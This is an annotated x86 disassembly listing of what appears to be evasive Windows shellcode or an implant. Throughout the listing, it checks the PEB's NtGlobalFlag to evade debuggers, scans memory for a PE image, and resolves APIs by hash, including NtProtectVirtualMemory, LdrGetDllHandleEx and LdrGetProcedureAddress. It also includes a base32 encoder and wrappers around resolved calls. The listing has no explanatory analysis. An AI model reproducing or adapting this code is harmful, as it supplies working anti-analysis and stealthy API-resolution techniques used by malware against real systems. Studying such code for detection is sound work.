.L1e33:
    mov ecx, 0x45
.L1e38:
    push esi
.L1e39:
    sub esp, 0x244
.L1e3f:
    lea esi, [esp + 0x12c]
.L1e46:
    mov edi, esi
.L1e48:
    rep stosd
.L1e4a:
    mov edx, dword ptr fs:[0x30]
.L1e51:
    movzx eax, byte ptr [edx + 0x68]
.L1e55:
    and eax, 0x70
.L1e58:
    cmp al, 0x70
.L1e5a:
    je .L2020
.L1e60:
    mov eax, dword ptr [edx + 0xc]
.L1e63:
    jmp short .L1e6b
.L1e65:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L1e68:
    sub eax, 1
.L1e6b:
    cmp word ptr [eax], 0x5a4d   /* literal "MZ" */
.L1e70:
    jne short .L1e68
.L1e72:
    mov edx, dword ptr [eax + 0x3c]
.L1e75:
    lea ecx, [edx - 0x40]
.L1e78:
    cmp ecx, 0x3bf
.L1e7e:
    ja short .L1e68
.L1e80:
    cmp dword ptr [eax + edx], 0x4550
.L1e87:
    jne short .L1e68
.L1e89:
    mov dword ptr [esp], esi
.L1e8c:
    mov dword ptr [esp + 8], eax
.L1e90:
    mov dword ptr [esp + 4], 0x7cd38ecb   /* API hash 0x7cd38ecb -> RtlFreeHeap */
.L1e98:
    mov dword ptr [esp + 0x1a0], eax
.L1e9f:
    call .L410
.L1ea4:
    mov dword ptr [esp], esi
.L1ea7:
    mov dword ptr [esp + 0x1c4], eax
.L1eae:
    mov eax, dword ptr [esp + 0x1a0]
.L1eb5:
    mov dword ptr [esp + 4], 0x5a6ec33a   /* API hash 0x5a6ec33a -> sprintf */
.L1ebd:
    mov dword ptr [esp + 8], eax
.L1ec1:
    call .L410
.L1ec6:
    mov dword ptr [esp], esi
.L1ec9:
    mov dword ptr [esp + 0x1b4], eax
.L1ed0:
    mov eax, dword ptr [esp + 0x1a0]
.L1ed7:
    mov dword ptr [esp + 4], 0xce1f3910   /* API hash 0xce1f3910 -> NtProtectVirtualMemory */
.L1edf:
    mov dword ptr [esp + 8], eax
.L1ee3:
    call .L410
.L1ee8:
    mov dword ptr [esp + 8], 1
.L1ef0:
    mov dword ptr [esp + 4], 0
.L1ef8:
    mov dword ptr [esp], eax
.L1efb:
    mov dword ptr [esp + 0x1cc], eax
.L1f02:
    call .L830
.L1f07:
    mov word ptr [esp + 0x1e6], ax
.L1f0f:
    mov eax, dword ptr [esp + 0x1cc]
.L1f16:
    mov dword ptr [esp], eax
.L1f19:
    call .L650
.L1f1e:
    mov dword ptr [esp], esi
.L1f21:
    mov dword ptr [esp + 0x1f4], eax
.L1f28:
    mov eax, dword ptr [esp + 0x1a0]
.L1f2f:
    mov dword ptr [esp + 4], 0x451b6c4c   /* API hash 0x451b6c4c -> LdrGetDllHandleEx */
.L1f37:
    mov dword ptr [esp + 8], eax
.L1f3b:
    call .L410
.L1f40:
    mov dword ptr [esp], esi
.L1f43:
    mov dword ptr [esp + 0x1d4], eax
.L1f4a:
    mov eax, dword ptr [esp + 0x1a0]
.L1f51:
    mov dword ptr [esp + 4], 0x12e6f825   /* API hash 0x12e6f825 -> LdrGetProcedureAddress */
.L1f59:
    mov dword ptr [esp + 8], eax
.L1f5d:
    call .L410
.L1f62:
    mov dword ptr [esp + 8], 1
.L1f6a:
    mov dword ptr [esp + 4], 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L1f72:
    mov dword ptr [esp], 0
.L1f79:
    mov dword ptr [esp + 0x1d0], eax
.L1f80:
    mov dword ptr [esp + 0x124], 0
.L1f8b:
    mov dword ptr [esp + 0x128], 0
.L1f96:
    call .L530
.L1f9b:
    mov dword ptr [esp], eax
.L1f9e:
    mov dword ptr [esp + 0x128], eax
.L1fa5:
    call .L25a0
.L1faa:
    mov dword ptr [esp + 8], 0
.L1fb2:
    add eax, eax
.L1fb4:
    mov dword ptr [esp + 4], 0
.L1fbc:
    mov word ptr [esp + 0x124], ax
.L1fc4:
    add eax, 2
.L1fc7:
    mov word ptr [esp + 0x126], ax
.L1fcf:
    lea eax, [esp + 0x1a4]
.L1fd6:
    mov dword ptr [esp + 0x10], eax
.L1fda:
    lea eax, [esp + 0x124]
.L1fe1:
    mov dword ptr [esp + 0xc], eax
.L1fe5:
    mov dword ptr [esp], 1
.L1fec:
    call dword ptr [esp + 0x1d4]
.L1ff3:
    mov ecx, 0x45
.L1ff8:
    sub esp, 0x14
.L1ffb:
    mov eax, dword ptr [esp + 0x254]
.L2002:
    mov edi, esp
.L2004:
    mov dword ptr [esp + 0x118], eax
.L200b:
    mov eax, dword ptr [esp + 0x250]
.L2012:
    mov dword ptr [esp + 0x114], eax
.L2019:
    rep movsd
.L201b:
    call .L1200
.L2020:
    add esp, 0x244
.L2026:
    pop esi
.L2027:
    pop edi
.L2028:
    ret
.L2029:
    nop
.L202a:
    nop
.L202b:
    nop
.L202c:
    nop
.L202d:
    nop
.L202e:
    nop
.L202f:
    nop
.L2030:
    mov edx, dword ptr [esp + 4]
.L2034:
    test edx, edx
.L2036:
    je short .L2060
.L2038:
    movsx eax, byte ptr [edx]
.L203b:
    xor ecx, ecx
.L203d:
    sub eax, 0x30
.L2040:
    cmp eax, 9
.L2043:
    ja short .L205c
.L2045:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2048:
    lea ecx, [ecx + ecx*4]
.L204b:
    add edx, 1
.L204e:
    lea ecx, [eax + ecx*2]
.L2051:
    movsx eax, byte ptr [edx]
.L2054:
    sub eax, 0x30
.L2057:
    cmp eax, 9
.L205a:
    jbe short .L2048
.L205c:
    mov eax, ecx
.L205e:
    ret
.L205f:
    nop
.L2060:
    xor ecx, ecx
.L2062:
    mov eax, ecx
.L2064:
    ret
.L2065:
    nop
.L2066:
    nop
.L2067:
    nop
.L2068:
    nop
.L2069:
    nop
.L206a:
    nop
.L206b:
    nop
.L206c:
    nop
.L206d:
    nop
.L206e:
    nop
.L206f:
    nop
.L2070:
    push ebp
.L2071:
    push edi
.L2072:
    push esi
.L2073:
    push ebx
.L2074:
    sub esp, 0x3c
.L2077:
    mov ebx, dword ptr [esp + 0x50]
.L207b:
    mov esi, dword ptr [esp + 0x54]
.L207f:
    lea ebp, [esp + 0x2c]
.L2083:
    mov dword ptr [esp + 0x18], 0
.L208b:
    mov edi, dword ptr [esp + 0x58]
.L208f:
    mov dword ptr [esp + 0x14], 0
.L2097:
    mov dword ptr [esp + 0x10], ebp
.L209b:
    mov dword ptr [esp + 0xc], 0
.L20a3:
    mov dword ptr [esp + 8], 1
.L20ab:
    mov dword ptr [esp + 4], 0
.L20b3:
    mov dword ptr [esp], esi
.L20b6:
    call dword ptr [ebx + 0x10c]
.L20bc:
    sub esp, 0x1c
.L20bf:
    mov eax, dword ptr [esp + 0x2c]
.L20c3:
    mov edx, dword ptr fs:[0x18]
.L20ca:
    add eax, 1
.L20cd:
    mov dword ptr [esp + 4], 8
.L20d5:
    mov dword ptr [esp + 8], eax
.L20d9:
    mov eax, dword ptr [edx + 0x30]
.L20dc:
    mov eax, dword ptr [eax + 0x18]
.L20df:
    mov dword ptr [esp], eax
.L20e2:
    call dword ptr [ebx + 0x90]
.L20e8:
    mov dword ptr [edi], eax
.L20ea:
    sub esp, 0xc
.L20ed:
    test eax, eax
.L20ef:
    je short .L2170
.L20f1:
    mov dword ptr [esp], esi
.L20f4:
    mov dword ptr [esp + 0x18], 0
.L20fc:
    mov dword ptr [esp + 0x14], 0
.L2104:
    mov dword ptr [esp + 0x10], ebp
.L2108:
    mov dword ptr [esp + 0xc], eax
.L210c:
    mov dword ptr [esp + 8], 1
.L2114:
    mov dword ptr [esp + 4], 0
.L211c:
    call dword ptr [ebx + 0x10c]
.L2122:
    sub esp, 0x1c
.L2125:
    mov esi, eax
.L2127:
    test eax, eax
.L2129:
    jne short .L2160
.L212b:
    mov edx, dword ptr [edi]
.L212d:
    mov eax, dword ptr fs:[0x18]
.L2133:
    mov dword ptr [esp + 8], edx
.L2137:
    mov dword ptr [esp + 4], 0
.L213f:
    mov eax, dword ptr [eax + 0x30]
.L2142:
    mov eax, dword ptr [eax + 0x18]
.L2145:
    mov dword ptr [esp], eax
.L2148:
    call dword ptr [ebx + 0x98]
.L214e:
    mov eax, esi
.L2150:
    sub esp, 0xc
.L2153:
    add esp, 0x3c
.L2156:
    pop ebx
.L2157:
    pop esi
.L2158:
    pop edi
.L2159:
    pop ebp
.L215a:
    ret
.L215b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L215f:
    nop
.L2160:
    mov esi, dword ptr [esp + 0x2c]
.L2164:
    add esp, 0x3c
.L2167:
    pop ebx
.L2168:
    mov eax, esi
.L216a:
    pop esi
.L216b:
    pop edi
.L216c:
    pop ebp
.L216d:
    ret
.L216e:
    .byte 0x66,0x90   /* nop */
.L2170:
    add esp, 0x3c
.L2173:
    mov esi, 0x7a
.L2178:
    pop ebx
.L2179:
    mov eax, esi
.L217b:
    pop esi
.L217c:
    pop edi
.L217d:
    pop ebp
.L217e:
    ret
.L217f:
    nop
.L2180:
    push ebp
.L2181:
    push edi
.L2182:
    push esi
.L2183:
    push ebx
.L2184:
    sub esp, 0x5c
.L2187:
    mov edx, dword ptr [esp + 0x78]
.L218b:
    mov dword ptr [esp + 0x2f], 0x44434241   /* literal "ABCD" */
.L2193:
    mov dword ptr [esp + 0x33], 0x48474645   /* literal "EFGH" */
.L219b:
    add edx, edx
.L219d:
    mov dword ptr [esp + 0x37], 0x4c4b4a49   /* literal "IJKL" */
.L21a5:
    mov dword ptr [esp + 0x3b], 0x504f4e4d   /* literal "MNOP" */
.L21ad:
    mov dword ptr [esp + 0x3f], 0x54535251   /* literal "QRST" */
.L21b5:
    mov dword ptr [esp + 0x43], 0x58575655   /* literal "UVWX" */
.L21bd:
    mov dword ptr [esp + 0x47], 0x33325a59   /* literal "YZ23" */
.L21c5:
    mov dword ptr [esp + 0x4b], 0x37363534   /* literal "4567" */
.L21cd:
    mov byte ptr [esp + 0x4f], 0
.L21d2:
    mov eax, dword ptr fs:[0x18]
.L21d8:
    mov dword ptr [esp + 8], edx
.L21dc:
    mov dword ptr [esp + 4], 8
.L21e4:
    mov eax, dword ptr [eax + 0x30]
.L21e7:
    mov eax, dword ptr [eax + 0x18]
.L21ea:
    mov dword ptr [esp], eax
.L21ed:
    mov eax, dword ptr [esp + 0x70]
.L21f1:
    call dword ptr [eax + 0x90]
.L21f7:
    sub esp, 0xc
.L21fa:
    mov ebp, eax
.L21fc:
    mov eax, dword ptr [esp + 0x7c]
.L2200:
    mov dword ptr [eax], ebp
.L2202:
    mov eax, dword ptr [esp + 0x78]
.L2206:
    test eax, eax
.L2208:
    je .L22fd
.L220e:
    mov dword ptr [esp + 0x10], 0
.L2216:
    mov dword ptr [esp + 0x14], 0
.L221e:
    .byte 0x66,0x90   /* nop */
.L2220:
    mov eax, dword ptr [esp + 0x78]
.L2224:
    sub eax, dword ptr [esp + 0x10]
.L2228:
    mov edi, 5
.L222d:
    cmp eax, 5
.L2230:
    cmovbe edi, eax
.L2233:
    xor edx, edx
.L2235:
    lea eax, [edi - 1]
.L2238:
    mov dword ptr [esp + 0x18], edi
.L223c:
    mov dword ptr [esp + 0x1c], eax
.L2240:
    jmp short .L2270
.L2242:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2248:
    mov ecx, ebx
.L224a:
    sar eax, cl
.L224c:
    mov ecx, eax
.L224e:
    mov eax, ecx
.L2250:
    mov edi, dword ptr [esp + 0x14]
.L2254:
    add ebp, edx
.L2256:
    add edx, 1
.L2259:
    and eax, 0x1f
.L225c:
    movzx eax, byte ptr [esp + eax + 0x2f]
.L2261:
    mov byte ptr [ebp + edi], al
.L2265:
    cmp edx, 8
.L2268:
    je short .L22de
.L226a:
    mov eax, dword ptr [esp + 0x7c]
.L226e:
    mov ebp, dword ptr [eax]
.L2270:
    lea ecx, [edx + edx*4]
.L2273:
    mov ebx, 3
.L2278:
    mov esi, ecx
.L227a:
    and ecx, 7
.L227d:
    sar esi, 3
.L2280:
    sub ebx, ecx
.L2282:
    cmp dword ptr [esp + 0x18], esi
.L2286:
    jle short .L22c0
.L2288:
    mov eax, dword ptr [esp + 0x10]
.L228c:
    lea edi, [esi + eax]
.L228f:
    mov eax, dword ptr [esp + 0x74]
.L2293:
    movzx eax, byte ptr [eax + edi]
.L2297:
    test ebx, ebx
.L2299:
    jg short .L2248
.L229b:
    sub ecx, 3
.L229e:
    shl eax, cl
.L22a0:
    mov ecx, eax
.L22a2:
    test ebx, ebx
.L22a4:
    je short .L224e
.L22a6:
    cmp dword ptr [esp + 0x1c], esi
.L22aa:
    jle short .L224e
.L22ac:
    mov esi, dword ptr [esp + 0x74]
.L22b0:
    lea ecx, [ebx + 8]
.L22b3:
    movzx esi, byte ptr [esi + edi + 1]
.L22b8:
    sar esi, cl
.L22ba:
    mov ecx, esi
.L22bc:
    or ecx, eax
.L22be:
    jmp short .L224e
.L22c0:
    mov edi, dword ptr [esp + 0x14]
.L22c4:
    mov ecx, dword ptr [esp + 0x7c]
.L22c8:
    lea eax, [edi + edx]
.L22cb:
    lea edx, [edi + 8]
.L22ce:
    jmp short .L22d2
.L22d0:
    mov ebp, dword ptr [ecx]
.L22d2:
    mov byte ptr [ebp + eax], 0x3d
.L22d7:
    add eax, 1
.L22da:
    cmp edx, eax
.L22dc:
    jne short .L22d0
.L22de:
    add dword ptr [esp + 0x10], 5
.L22e3:
    mov eax, dword ptr [esp + 0x10]
.L22e7:
    add dword ptr [esp + 0x14], 8
.L22ec:
    cmp dword ptr [esp + 0x78], eax
.L22f0:
    jbe short .L2305
.L22f2:
    mov eax, dword ptr [esp + 0x7c]
.L22f6:
    mov ebp, dword ptr [eax]
.L22f8:
    jmp .L2220
.L22fd:
    mov dword ptr [esp + 0x14], 0
.L2305:
    mov eax, dword ptr [esp + 0x14]
.L2309:
    add esp, 0x5c
.L230c:
    pop ebx
.L230d:
    pop esi
.L230e:
    pop edi
.L230f:
    pop ebp
.L2310:
    ret
.L2311:
    nop
.L2312:
    nop
.L2313:
    nop
.L2314:
    nop
.L2315:
    nop
.L2316:
    nop
.L2317:
    nop
.L2318:
    nop
.L2319:
    nop
.L231a:
    nop
.L231b:
    nop
.L231c:
    nop
.L231d:
    nop
.L231e:
    nop
.L231f:
    nop
.L2320:
    push ebp
.L2321:
    push edi
.L2322:
    push esi
.L2323:
    push ebx
.L2324:
    sub esp, 0x3c
.L2327:
    mov ebx, dword ptr [esp + 0x50]
.L232b:
    mov esi, dword ptr [esp + 0x54]
.L232f:
    lea ebp, [esp + 0x2c]
.L2333:
    mov dword ptr [esp + 0xc], 0
.L233b:
    mov edi, dword ptr [esp + 0x58]
.L233f:
    mov dword ptr [esp + 0x10], ebp
.L2343:
    mov dword ptr [esp + 8], 0x40000001
.L234b:
    mov dword ptr [esp + 4], edi
.L234f:
    mov dword ptr [esp], esi
.L2352:
    call dword ptr [ebx + 0x110]
.L2358:
    sub esp, 0x14
.L235b:
    mov eax, dword ptr [esp + 0x2c]
.L235f:
    mov ecx, dword ptr fs:[0x18]
.L2366:
    add eax, 1
.L2369:
    mov dword ptr [esp + 4], 8
.L2371:
    mov dword ptr [esp + 8], eax
.L2375:
    mov eax, dword ptr [ecx + 0x30]
.L2378:
    mov eax, dword ptr [eax + 0x18]
.L237b:
    mov dword ptr [esp], eax
.L237e:
    call dword ptr [ebx + 0x90]
.L2384:
    sub esp, 0xc
.L2387:
    mov edx, dword ptr [esp + 0x5c]
.L238b:
    mov dword ptr [edx], eax
.L238d:
    test eax, eax
.L238f:
    je short .L2400
.L2391:
    mov dword ptr [esp], esi
.L2394:
    mov dword ptr [esp + 0x10], ebp
.L2398:
    mov dword ptr [esp + 0xc], eax
.L239c:
    mov dword ptr [esp + 8], 0x40000001
.L23a4:
    mov dword ptr [esp + 4], edi
.L23a8:
    call dword ptr [ebx + 0x110]
.L23ae:
    sub esp, 0x14
.L23b1:
    mov esi, eax
.L23b3:
    test eax, eax
.L23b5:
    jne short .L23f0
.L23b7:
    mov ecx, dword ptr [esp + 0x5c]
.L23bb:
    mov eax, dword ptr fs:[0x18]
.L23c1:
    mov edx, dword ptr [ecx]
.L23c3:
    mov dword ptr [esp + 4], 0
.L23cb:
    mov dword ptr [esp + 8], edx
.L23cf:
    mov eax, dword ptr [eax + 0x30]
.L23d2:
    mov eax, dword ptr [eax + 0x18]
.L23d5:
    mov dword ptr [esp], eax
.L23d8:
    call dword ptr [ebx + 0x98]
.L23de:
    mov eax, esi
.L23e0:
    sub esp, 0xc
.L23e3:
    add esp, 0x3c
.L23e6:
    pop ebx
.L23e7:
    pop esi
.L23e8:
    pop edi
.L23e9:
    pop ebp
.L23ea:
    ret
.L23eb:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L23ef:
    nop
.L23f0:
    add esp, 0x3c
.L23f3:
    mov esi, 1
.L23f8:
    pop ebx
.L23f9:
    mov eax, esi
.L23fb:
    pop esi
.L23fc:
    pop edi
.L23fd:
    pop ebp
.L23fe:
    ret
.L23ff:
    nop
.L2400:
    add esp, 0x3c
.L2403:
    mov esi, 0x7a
.L2408:
    pop ebx
.L2409:
    mov eax, esi
.L240b:
    pop esi
.L240c:
    pop edi
.L240d:
    pop ebp
.L240e:
    ret
.L240f:
    nop
.L2410:
    push edi
.L2411:
    push esi
.L2412:
    mov eax, dword ptr [esp + 0xc]
.L2416:
    mov esi, dword ptr [esp + 0x10]
.L241a:
    mov ecx, dword ptr [esp + 0x14]
.L241e:
    test eax, eax
.L2420:
    je short .L2440
.L2422:
    test esi, esi
.L2424:
    je short .L2440
.L2426:
    lea edx, [eax + ecx]
.L2429:
    mov edi, eax
.L242b:
    test ecx, ecx
.L242d:
    je short .L2435
.L242f:
    nop
.L2430:
    movsb
.L2431:
    cmp edi, edx
.L2433:
    jne short .L2430
.L2435:
    pop esi
.L2436:
    pop edi
.L2437:
    ret
.L2438:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L243f:
    nop
.L2440:
    xor eax, eax
.L2442:
    pop esi
.L2443:
    pop edi
.L2444:
    ret
.L2445:
    nop
.L2446:
    nop
.L2447:
    nop
.L2448:
    nop
.L2449:
    nop
.L244a:
    nop
.L244b:
    nop
.L244c:
    nop
.L244d:
    nop
.L244e:
    nop
.L244f:
    nop
.L2450:
    push edi
.L2451:
    push esi
.L2452:
    push ebx
.L2453:
    mov ecx, dword ptr [esp + 0x10]
.L2457:
    mov esi, dword ptr [esp + 0x14]
.L245b:
    test ecx, ecx
.L245d:
    je short .L2492
.L245f:
    test esi, esi
.L2461:
    je short .L2492
.L2463:
    mov eax, esi
.L2465:
    call .L2510
.L246a:
    mov ebx, eax
.L246c:
    mov eax, ecx
.L246e:
    call .L2510
.L2473:
    lea edi, [ecx + eax]
.L2476:
    test ebx, ebx
.L2478:
    je short .L248f
.L247a:
    lea eax, [esi + ebx]
.L247d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2480:
    movsb
.L2481:
    cmp esi, eax
.L2483:
    jne short .L2480
.L2485:
    mov eax, ecx
.L2487:
    call .L2510
.L248c:
    lea edi, [ecx + eax]
.L248f:
    mov byte ptr [edi], 0
.L2492:
    pop ebx
.L2493:
    pop esi
.L2494:
    pop edi
.L2495:
    ret
.L2496:
    nop
.L2497:
    nop
.L2498:
    nop
.L2499:
    nop
.L249a:
    nop
.L249b:
    nop
.L249c:
    nop
.L249d:
    nop
.L249e:
    nop
.L249f:
    nop
.L24a0:
    push esi
.L24a1:
    push ebx
.L24a2:
    mov ebx, dword ptr [esp + 0xc]
.L24a6:
    mov esi, dword ptr [esp + 0x10]
.L24aa:
    test ebx, ebx
.L24ac:
    je short .L24e8
.L24ae:
    test esi, esi
.L24b0:
    je short .L24e8
.L24b2:
    xor eax, eax
.L24b4:
    jmp short .L24c7
.L24b6:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L24bd:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L24c0:
    add eax, 1
.L24c3:
    cmp dl, cl
.L24c5:
    jne short .L24e0
.L24c7:
    movzx edx, byte ptr [ebx + eax]
.L24cb:
    movzx ecx, byte ptr [esi + eax]
.L24cf:
    test dl, dl
.L24d1:
    jne short .L24c0
.L24d3:
    movzx eax, cl
.L24d6:
    neg eax
.L24d8:
    pop ebx
.L24d9:
    pop esi
.L24da:
    ret
.L24db:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L24df:
    nop
.L24e0:
    movzx eax, dl
.L24e3:
    pop ebx
.L24e4:
    pop esi
.L24e5:
    sub eax, ecx
.L24e7:
    ret
.L24e8:
    mov eax, 0xffffffff
.L24ed:
    jmp short .L24d8
.L24ef:
    nop
.L24f0:
    mov eax, dword ptr [esp + 4]
.L24f4:
    test eax, eax
.L24f6:
    je short .L2500
.L24f8:
    .byte 0xe9,0x13,0x00,0x00,0x00   /* jmp 0x2510 */
.L24fd:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2500:
    xor eax, eax
.L2502:
    ret
.L2503:
    nop
.L2504:
    nop
.L2505:
    nop
.L2506:
    nop
.L2507:
    nop
.L2508:
    nop
.L2509:
    nop
.L250a:
    nop
.L250b:
    nop
.L250c:
    nop
.L250d:
    nop
.L250e:
    nop
.L250f:
    nop
.L2510:
    mov edx, eax
.L2512:
    xor eax, eax
.L2514:
    cmp byte ptr [edx], 0
.L2517:
    je short .L2530
.L2519:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2520:
    add eax, 1
.L2523:
    cmp byte ptr [edx + eax], 0
.L2527:
    jne short .L2520
.L2529:
    ret
.L252a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2530:
    ret
.L2531:
    nop
.L2532:
    nop
.L2533:
    nop
.L2534:
    nop
.L2535:
    nop
.L2536:
    nop
.L2537:
    nop
.L2538:
    nop
.L2539:
    nop
.L253a:
    nop
.L253b:
    nop
.L253c:
    nop
.L253d:
    nop
.L253e:
    nop
.L253f:
    nop
.L2540:
    push esi
.L2541:
    push ebx
.L2542:
    mov ecx, dword ptr [esp + 0xc]
.L2546:
    mov ebx, dword ptr [esp + 0x10]
.L254a:
    test ecx, ecx
.L254c:
    je short .L2590
.L254e:
    test ebx, ebx
.L2550:
    je short .L2590
.L2552:
    movzx esi, byte ptr [ebx]
.L2555:
    mov eax, ecx
.L2557:
    mov edx, esi
.L2559:
    test dl, dl
.L255b:
    jne short .L2563
.L255d:
    jmp short .L258a
.L255f:
    nop
.L2560:
    add ecx, 1
.L2563:
    movzx eax, byte ptr [ecx]
.L2566:
    test al, al
.L2568:
    je short .L2590
.L256a:
    mov edx, esi
.L256c:
    cmp dl, al
.L256e:
    jne short .L2560
.L2570:
    xor eax, eax
.L2572:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2578:
    cmp byte ptr [ecx + eax], dl
.L257b:
    jne short .L2560
.L257d:
    add eax, 1
.L2580:
    movzx edx, byte ptr [ebx + eax]
.L2584:
    test dl, dl
.L2586:
    jne short .L2578
.L2588:
    mov eax, ecx
.L258a:
    pop ebx
.L258b:
    pop esi
.L258c:
    ret
.L258d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2590:
    xor eax, eax
.L2592:
    pop ebx
.L2593:
    pop esi
.L2594:
    ret
.L2595:
    nop
.L2596:
    nop
.L2597:
    nop
.L2598:
    nop
.L2599:
    nop
.L259a:
    nop
.L259b:
    nop
.L259c:
    nop
.L259d:
    nop
.L259e:
    nop
.L259f:
    nop
.L25a0:
    mov eax, dword ptr [esp + 4]
.L25a4:
    test eax, eax
.L25a6:
    je short .L25b0
.L25a8:
    .byte 0xe9,0x13,0x00,0x00,0x00   /* jmp 0x25c0 */
.L25ad:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L25b0:
    xor eax, eax
.L25b2:
    ret
.L25b3:
    nop
.L25b4:
    nop
.L25b5:
    nop
.L25b6:
    nop
.L25b7:
    nop
.L25b8:
    nop
.L25b9:
    nop
.L25ba:
    nop
.L25bb:
    nop
.L25bc:
    nop
.L25bd:
    nop
.L25be:
    nop
.L25bf:
    nop
.L25c0:
    cmp word ptr [eax], 0
.L25c4:
    je short .L2605
.L25c6:
    xor edx, edx
.L25c8:
    jmp short .L25f0
.L25ca:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L25d0:
    cmp word ptr [eax + edx*2 + 4], 0
.L25d6:
    lea ecx, [edx + 2]
.L25d9:
    je short .L25fb
.L25db:
    cmp word ptr [eax + edx*2 + 6], 0
.L25e1:
    lea ecx, [edx + 3]
.L25e4:
    je short .L25fb
.L25e6:
    add edx, 4
.L25e9:
    cmp word ptr [eax + edx*2], 0
.L25ee:
    je short .L2600
.L25f0:
    cmp word ptr [eax + edx*2 + 2], 0
.L25f6:
    lea ecx, [edx + 1]
.L25f9:
    jne short .L25d0
.L25fb:
    mov eax, ecx
.L25fd:
    ret
.L25fe:
    .byte 0x66,0x90   /* nop */
.L2600:
    mov ecx, edx
.L2602:
    mov eax, ecx
.L2604:
    ret
.L2605:
    xor ecx, ecx
.L2607:
    jmp short .L25fb
.L2609:
    nop
.L260a:
    nop
.L260b:
    nop
.L260c:
    nop
.L260d:
    nop
.L260e:
    nop
.L260f:
    nop
.L2610:
    movsx eax, byte ptr [esp + 8]
.L2615:
    add eax, dword ptr [esp + 4]
.L2619:
    mov edx, eax
.L261b:
    shr eax, 8
.L261e:
    add eax, edx
.L2620:
    mov edx, eax
.L2622:
    shl edx, 7
.L2625:
    xor eax, edx
.L2627:
    ret
.L2628:
    nop
.L2629:
    nop
.L262a:
    nop
.L262b:
    nop
.L262c:
    nop
.L262d:
    nop
.L262e:
    nop
.L262f:
    nop
.L2630:
    movzx eax, byte ptr [esp + 8]
.L2635:
    add eax, dword ptr [esp + 4]
.L2639:
    mov edx, eax
.L263b:
    shr eax, 8
.L263e:
    add eax, edx
.L2640:
    mov edx, eax
.L2642:
    shl edx, 7
.L2645:
    xor eax, edx
.L2647:
    ret
.L2648:
    nop
.L2649:
    nop
.L264a:
    nop
.L264b:
    nop
.L264c:
    nop
.L264d:
    nop
.L264e:
    nop
.L264f:
    nop
.L2650:
    push ebx
.L2651:
    sub esp, 0x28
.L2654:
    mov ebx, dword ptr [esp + 0x30]
.L2658:
    call .L690
.L265d:
    test eax, eax
.L265f:
    jne short .L266d
.L2661:
    movzx eax, word ptr [ebx + 0xb8]
.L2668:
    test ax, ax
.L266b:
    jne short .L26b0
.L266d:
    mov eax, dword ptr [esp + 0x48]
.L2671:
    mov dword ptr [esp + 0x14], eax
.L2675:
    mov eax, dword ptr [esp + 0x44]
.L2679:
    mov dword ptr [esp + 0x10], eax
.L267d:
    mov eax, dword ptr [esp + 0x40]
.L2681:
    mov dword ptr [esp + 0xc], eax
.L2685:
    mov eax, dword ptr [esp + 0x3c]
.L2689:
    mov dword ptr [esp + 8], eax
.L268d:
    mov eax, dword ptr [esp + 0x38]
.L2691:
    mov dword ptr [esp + 4], eax
.L2695:
    mov eax, dword ptr [esp + 0x34]
.L2699:
    mov dword ptr [esp], eax
.L269c:
    call dword ptr [ebx + 0x9c]
.L26a2:
    sub esp, 0x18
.L26a5:
    add esp, 0x28
.L26a8:
    pop ebx
.L26a9:
    ret
.L26aa:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L26b0:
    mov edx, dword ptr [ebx + 0xc4]
.L26b6:
    mov dword ptr [esp + 0x18], eax
.L26ba:
    mov eax, dword ptr [esp + 0x48]
.L26be:
    mov dword ptr [esp + 0x1c], edx
.L26c2:
    mov dword ptr [esp + 0x14], eax
.L26c6:
    mov eax, dword ptr [esp + 0x44]
.L26ca:
    mov dword ptr [esp + 0x10], eax
.L26ce:
    mov eax, dword ptr [esp + 0x40]
.L26d2:
    mov dword ptr [esp + 0xc], eax
.L26d6:
    mov eax, dword ptr [esp + 0x3c]
.L26da:
    mov dword ptr [esp + 8], eax
.L26de:
    mov eax, dword ptr [esp + 0x38]
.L26e2:
    mov dword ptr [esp + 4], eax
.L26e6:
    mov eax, dword ptr [esp + 0x34]
.L26ea:
    mov dword ptr [esp], eax
.L26ed:
    call .L7
.L26f2:
    add esp, 0x28
.L26f5:
    pop ebx
.L26f6:
    ret
.L26f7:
    nop
.L26f8:
    nop
.L26f9:
    nop
.L26fa:
    nop
.L26fb:
    nop
.L26fc:
    nop
.L26fd:
    nop
.L26fe:
    nop
.L26ff:
    nop
.L2700:
    push ebx
.L2701:
    sub esp, 0x28
.L2704:
    mov ebx, dword ptr [esp + 0x30]
.L2708:
    call .L690
.L270d:
    test eax, eax
.L270f:
    jne short .L271d
.L2711:
    movzx eax, word ptr [ebx + 0xba]
.L2718:
    test ax, ax
.L271b:
    jne short .L2758
.L271d:
    mov eax, dword ptr [esp + 0x44]
.L2721:
    mov dword ptr [esp + 0x10], eax
.L2725:
    mov eax, dword ptr [esp + 0x40]
.L2729:
    mov dword ptr [esp + 0xc], eax
.L272d:
    mov eax, dword ptr [esp + 0x3c]
.L2731:
    mov dword ptr [esp + 8], eax
.L2735:
    mov eax, dword ptr [esp + 0x38]
.L2739:
    mov dword ptr [esp + 4], eax
.L273d:
    mov eax, dword ptr [esp + 0x34]
.L2741:
    mov dword ptr [esp], eax
.L2744:
    call dword ptr [ebx + 0xa0]
.L274a:
    sub esp, 0x14
.L274d:
    add esp, 0x28
.L2750:
    pop ebx
.L2751:
    ret
